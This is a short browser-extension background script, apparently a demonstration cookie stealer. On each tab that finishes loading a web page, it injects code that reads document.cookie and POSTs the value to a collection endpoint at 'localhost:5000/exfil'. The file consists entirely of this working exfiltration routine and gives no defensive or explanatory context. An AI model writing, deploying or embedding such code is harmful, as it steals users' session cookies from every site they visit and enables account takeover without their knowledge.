browser.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {

  if (changeInfo.status === "complete" && tab.url.startsWith("http")) {

    browser.tabs.executeScript(tabId, {
      code: `
        (function() {
          const data = document.cookie;

          fetch("http://localhost:5000/exfil", {
            method: "POST",
            headers: { "Content-Type": "text/plain" },
            body: data
          });
        })();
      `
    });

  }

});
